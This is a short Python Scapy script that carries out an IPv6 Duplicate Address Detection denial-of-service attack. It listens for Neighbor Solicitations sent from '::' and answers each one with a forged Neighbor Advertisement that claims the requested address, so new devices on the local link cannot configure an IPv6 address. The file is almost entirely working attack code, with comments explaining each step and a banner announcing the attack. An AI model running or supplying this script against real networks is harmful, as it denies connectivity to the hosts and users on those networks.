from scapy.all import *

def spoof_dad(pkt):
    # Checks if the packet is a Neighbor Solicitation (NS) and originates from the IP "::" (DAD attempt)
    if ICMPv6ND_NS in pkt and pkt[IPv6].src == "::":
        target_ip = pkt[ICMPv6ND_NS].tgt
        print(f"[!] Intercepted DAD request for {target_ip}. Defending it (spoofing)!")
        
        # Construct the fake Neighbor Advertisement (NA)
        # Stating: "I am the owner of this IP!"
        na_pkt = (
            Ether(src=get_if_hwaddr("eth0"), dst="33:33:00:00:00:01") /
            IPv6(src=target_ip, dst="ff02::1") /
            ICMPv6ND_NA(tgt=target_ip, R=0, S=0, O=1) /
            ICMPv6NDOptDstLLAddr(lladdr=get_if_hwaddr("eth0"))
        )
        sendp(na_pkt, iface="eth0", verbose=False)

print("Starting DAD DoS Attack... Listening for new devices trying to claim an IP.")
# Listens for ICMPv6 traffic and calls the spoof_dad function when it detects something
sniff(filter="icmp6", prn=spoof_dad, store=False)
